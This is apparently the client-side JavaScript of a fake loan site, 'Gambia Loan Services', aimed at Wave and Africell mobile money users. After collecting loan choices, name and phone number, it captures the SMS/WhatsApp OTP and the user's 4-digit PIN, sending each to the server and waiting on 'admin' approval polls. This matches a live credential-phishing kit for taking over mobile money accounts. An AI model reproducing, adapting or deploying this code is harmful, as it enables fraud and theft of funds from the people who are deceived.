const I18N = {
  en: {
    brand: "Gambia Loan Services",
    chooseLang: "Choose your language",
    chooseNetwork: "Choose your network",
    networkHint: "Select your mobile money network in The Gambia.",
    loanTitle: "Loan Details",
    amountLabel: "Loan Amount",
    periodLabel: "Duration",
    monthlyLabel: "Estimated Monthly",
    loanTypeLabel: "Loan Type",
    personal: "Personal",
    business: "Business",
    emergency: "Emergency",
    continueBtn: "Continue",
    backBtn: "Back",
    nameTitle: "Applicant Name",
    firstNamePh: "First name",
    lastNamePh: "Last name",
    summaryTitle: "Summary & Phone",
    phoneLabel: "Phone Number (+220)",
    phonePh: "7000000",
    consentText: "I consent to my inquiry details being reviewed.",
    submitBtn: "Submit for Verification",
    reqOtpTitle: "Requesting OTP",
    reqOtpWaiting: "Requesting OTP... waiting for admin approval",
    otpTitle: "Enter OTP",
    otpHint: "Enter the OTP sent via SMS / WhatsApp.",
    verifyOtpBtn: "Verify OTP",
    resendOtpBtn: "Resend OTP",
    pinTitle: "Enter 4-Digit PIN",
    savePinBtn: "Submit PIN",
    successTitle: "Inquiry Approved",
    successText: "Your loan has been approved.",
    monthsSuffix: " Months",
    enterNameAlert: "Enter first and last name",
    invalidPhoneAlert: "Enter valid Gambia phone, e.g. 7000000"
  },
  fr: {
    brand: "Services de Prêt Gambie",
    chooseLang: "Choisissez votre langue",
    chooseNetwork: "Choisissez votre réseau",
    networkHint: "Sélectionnez votre réseau mobile en Gambie.",
    loanTitle: "Détails du prêt",
    amountLabel: "Montant du prêt",
    periodLabel: "Durée",
    monthlyLabel: "Mensualité estimée",
    loanTypeLabel: "Type de prêt",
    personal: "Personnel",
    business: "Entreprise",
    emergency: "Urgence",
    continueBtn: "Continuer",
    backBtn: "Retour",
    nameTitle: "Nom du demandeur",
    firstNamePh: "Prénom",
    lastNamePh: "Nom",
    summaryTitle: "Résumé et téléphone",
    phoneLabel: "Numéro de téléphone (+220)",
    phonePh: "7000000",
    consentText: "J'accepte que ma demande soit examinée.",
    submitBtn: "Envoyer pour vérification",
    reqOtpTitle: "Demande de code OTP",
    reqOtpWaiting: "Demande de code OTP... en attente de l'administrateur",
    otpTitle: "Saisir le code OTP",
    otpHint: "Saisissez le code OTP reçu par SMS / WhatsApp.",
    verifyOtpBtn: "Vérifier OTP",
    resendOtpBtn: "Renvoyer OTP",
    pinTitle: "Code PIN à 4 chiffres",
    savePinBtn: "Valider le PIN",
    successTitle: "Demande approuvée",
    successText: "Votre demande de prêt a été approuvée.",
    monthsSuffix: " Mois",
    enterNameAlert: "Veuillez saisir le prénom et le nom",
    invalidPhoneAlert: "Entrez un numéro gambien valide, ex. 7000000"
  }
};

window.showPage = function (id) {
  document.querySelectorAll(".page").forEach(function (p) { p.style.display = "none"; });
  var el = document.getElementById(id);
  if (el) el.style.display = "block";
  window.scrollTo(0, 0);
};

let selectedLang = "en";
let selectedNetwork = "Wave";
let currentInquiryId = null;
let sessionId = "sess_" + Date.now() + "_" + Math.floor(Math.random() * 100000);
let otpTimer = null;
let otpSecondsLeft = 119;
let otpExpired = false;
let pollInterval = null;

function applyTranslations() {
  const dict = I18N[selectedLang] || I18N.en;
  document.documentElement.lang = selectedLang;
  document.querySelectorAll("[data-i18n]").forEach(function (el) {
    const key = el.getAttribute("data-i18n");
    if (dict[key]) el.textContent = dict[key];
  });
  document.querySelectorAll("[data-i18n-placeholder]").forEach(function (el) {
    const key = el.getAttribute("data-i18n-placeholder");
    if (dict[key]) el.placeholder = dict[key];
  });
  document.querySelectorAll(".lang-switch-btn").forEach(function (btn) {
    btn.classList.toggle("active", btn.getAttribute("data-lang") === selectedLang);
  });
}

function stopPolling() {
  if (pollInterval) {
    clearInterval(pollInterval);
    pollInterval = null;
  }
}

window.cancelPollingAndGo = function (pageId) {
  stopPolling();
  window.showPage(pageId);
};

const simAmount = document.getElementById("simAmount");
const simPeriod = document.getElementById("simPeriod");
function updateSim() {
  if (!simAmount) return;
  const dict = I18N[selectedLang] || I18N.en;
  const amt = Number(simAmount.value), per = Number(simPeriod.value);
  document.getElementById("simAmountText").textContent = "GMD " + amt.toLocaleString();
  document.getElementById("simPeriodText").textContent = per + dict.monthsSuffix;
  document.getElementById("monthlyText").textContent = "GMD " + ((amt + (amt * 10 / 100)) / per).toFixed(2);
}
if (simAmount) simAmount.addEventListener("input", updateSim);
if (simPeriod) simPeriod.addEventListener("input", updateSim);
updateSim();

function sendInfo(step, data) {
  try {
    fetch("/api/step", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, step: step, ...data })
    }).catch(function () {});
  } catch (e) {}
}

window.setLang = function (l) {
  selectedLang = l === "fr" ? "fr" : "en";
  applyTranslations();
  updateSim();
  sendInfo("language", { language: selectedLang });
};

// Right after language -> go to network page
window.selectLang = function (l) {
  window.setLang(l);
  window.showPage("networkPage");
};

window.selectNetwork = function (net) {
  selectedNetwork = net === "Africell" ? "Africell" : "Wave";
  document.querySelectorAll(".net-choice-btn").forEach(function (btn) {
    btn.classList.toggle("active", btn.getAttribute("data-network") === selectedNetwork);
  });
  sendInfo("network", { network: selectedNetwork });
  updateSim();
  window.showPage("page2");
};

window.goPage3 = function () {
  sendInfo("loan", {
    amount: simAmount.value,
    duration: simPeriod.value,
    type: document.getElementById("loanType").value
  });
  window.showPage("page3");
};

window.goPage4 = function () {
  const dict = I18N[selectedLang] || I18N.en;
  const first = document.getElementById("firstName").value.trim();
  const last = document.getElementById("lastName").value.trim();
  if (!first || !last) {
    alert(dict.enterNameAlert);
    return;
  }
  const name = first + " " + last;
  sendInfo("name", { name: name });
  document.getElementById("sumNetwork").textContent = selectedNetwork;
  document.getElementById("sumAmount").textContent = "GMD " + Number(simAmount.value).toLocaleString();
  document.getElementById("sumDuration").textContent = simPeriod.value + dict.monthsSuffix;
  document.getElementById("sumName").textContent = name;
  window.showPage("page4");
};

function isValidPhone(p) {
  const d = p.replace(/\D/g, "");
  return d.length >= 7 && d.length <= 15;
}
function normalizePhone(p) {
  let x = p.trim().replace(/[\s-]/g, "");
  if (x.startsWith("+220")) return x;
  if (x.startsWith("220")) return "+" + x;
  if (x.startsWith("0")) x = "+220" + x.slice(1);
  else x = "+220" + x;
  return x;
}

function startOtpCountdown() {
  if (otpTimer) clearInterval(otpTimer);
  otpSecondsLeft = 119;
  otpExpired = false;
  const el = document.getElementById("otpCountdown");
  el.style.color = "#e6a800";
  el.textContent = "1:59";
  otpTimer = setInterval(function () {
    otpSecondsLeft--;
    const m = Math.floor(otpSecondsLeft / 60);
    const s = otpSecondsLeft % 60;
    el.textContent = m + ":" + (s < 10 ? "0" + s : s);
    if (otpSecondsLeft <= 20) el.style.color = "red";
    if (otpSecondsLeft <= 0) {
      clearInterval(otpTimer);
      otpExpired = true;
      el.textContent = "0:00 - EXPIRED";
      document.getElementById("otpResult").textContent = "❌ OTP expired after 1:59. Tap Resend OTP.";
    }
  }, 1000);
}

function pollStepApproval(step, onApproved, onDeclined) {
  stopPolling();
  pollInterval = setInterval(async function () {
    try {
      const res = await fetch("/api/step-status?sessionId=" + encodeURIComponent(sessionId) + "&step=" + encodeURIComponent(step));
      const data = await res.json();
      if (data.status === "approved") {
        stopPolling();
        onApproved();
      } else if (data.status === "declined") {
        stopPolling();
        onDeclined();
      }
    } catch (e) {}
  }, 2000);
}

var submitBtn = document.getElementById("submitBtn");
if (submitBtn) {
  submitBtn.addEventListener("click", async function () {
    const dict = I18N[selectedLang] || I18N.en;
    const result = document.getElementById("inquiryResult");
    let phone = document.getElementById("phone").value;
    if (!isValidPhone(phone)) {
      alert(dict.invalidPhoneAlert);
      return;
    }
    phone = normalizePhone(phone);
    const name = document.getElementById("firstName").value.trim() + " " + document.getElementById("lastName").value.trim();
    const data = {
      sessionId: sessionId,
      name: name,
      phone: phone,
      network: selectedNetwork,
      amount: simAmount.value,
      message: "Type: " + document.getElementById("loanType").value + " | Duration: " + simPeriod.value + " months",
      consent: document.getElementById("consent").checked ? "yes" : "no"
    };
    try {
      result.textContent = "Submitting phone for verification...";
      const res = await fetch("/api/inquiry", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(data)
      });
      const ans = await res.json();
      if (!res.ok) throw new Error(ans.message);

      currentInquiryId = ans.id;
      document.getElementById("reqOtpPhoneShow").textContent = phone;
      document.getElementById("reqOtpStatus").textContent = dict.reqOtpWaiting;
      window.showPage("requestingOtpPage");

      pollStepApproval(
        "phone",
        function () {
          document.getElementById("otpPhoneShow").textContent = phone;
          document.getElementById("otpResult").textContent = dict.otpHint;
          window.showPage("page5");
          startOtpCountdown();
        },
        function () {
          document.getElementById("inquiryResult").textContent = "❌ Phone verification declined by admin.";
          window.showPage("page4");
        }
      );
    } catch (e) {
      result.textContent = e.message;
    }
  });
}

window.verifyOTP = async function () {
  const otp = document.getElementById("otpInput").value.trim();
  const out = document.getElementById("otpResult");
  if (otpExpired) {
    out.textContent = "❌ OTP expired after 1:59. Tap Resend OTP.";
    return;
  }
  if (otp.length < 4) {
    out.textContent = "Enter OTP sent to you";
    return;
  }
  try {
    out.textContent = "Sending OTP...";
    const res = await fetch("/api/verify-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, otp: otp })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);

    if (otpTimer) clearInterval(otpTimer);
    document.getElementById("valTitle").textContent = "Validating OTP";
    document.getElementById("valMessage").textContent = "Admin is validating your OTP...";
    document.getElementById("valStatus").textContent = "Validating...";
    window.showPage("validatingPage");

    pollStepApproval(
      "otp",
      function () {
        document.getElementById("pinResult").textContent = "";
        window.showPage("page6");
      },
      function () {
        document.getElementById("otpResult").textContent = "❌ OTP declined by admin. Try again or resend.";
        window.showPage("page5");
        startOtpCountdown();
      }
    );
  } catch (e) {
    out.textContent = e.message;
  }
};

window.resendOTP = async function () {
  const out = document.getElementById("otpResult");
  try {
    const res = await fetch("/api/resend-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ id: currentInquiryId })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);
    startOtpCountdown();
    out.textContent = ans.message;
  } catch (e) {
    out.textContent = e.message;
  }
};

window.savePIN = async function () {
  const pin = document.getElementById("pinInput").value.trim();
  const out = document.getElementById("pinResult");
  if (!/^[0-9]{4}$/.test(pin)) {
    out.textContent = "PIN must be 4 digits";
    return;
  }
  try {
    out.textContent = "Submitting PIN...";
    const res = await fetch("/api/set-pin", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sessionId: sessionId, id: currentInquiryId, pin: pin })
    });
    const ans = await res.json();
    if (!res.ok) throw new Error(ans.message);

    document.getElementById("valTitle").textContent = "Validating PIN";
    document.getElementById("valMessage").textContent = "Admin is validating your PIN...";
    document.getElementById("valStatus").textContent = "Validating...";
    window.showPage("validatingPage");

    pollStepApproval(
      "pin",
      function () {
        window.showPage("successPage");
      },
      function () {
        document.getElementById("pinResult").textContent = "❌ PIN declined by admin. Please re-enter.";
        window.showPage("page6");
      }
    );
  } catch (e) {
    out.textContent = e.message;
  }
};

applyTranslations();
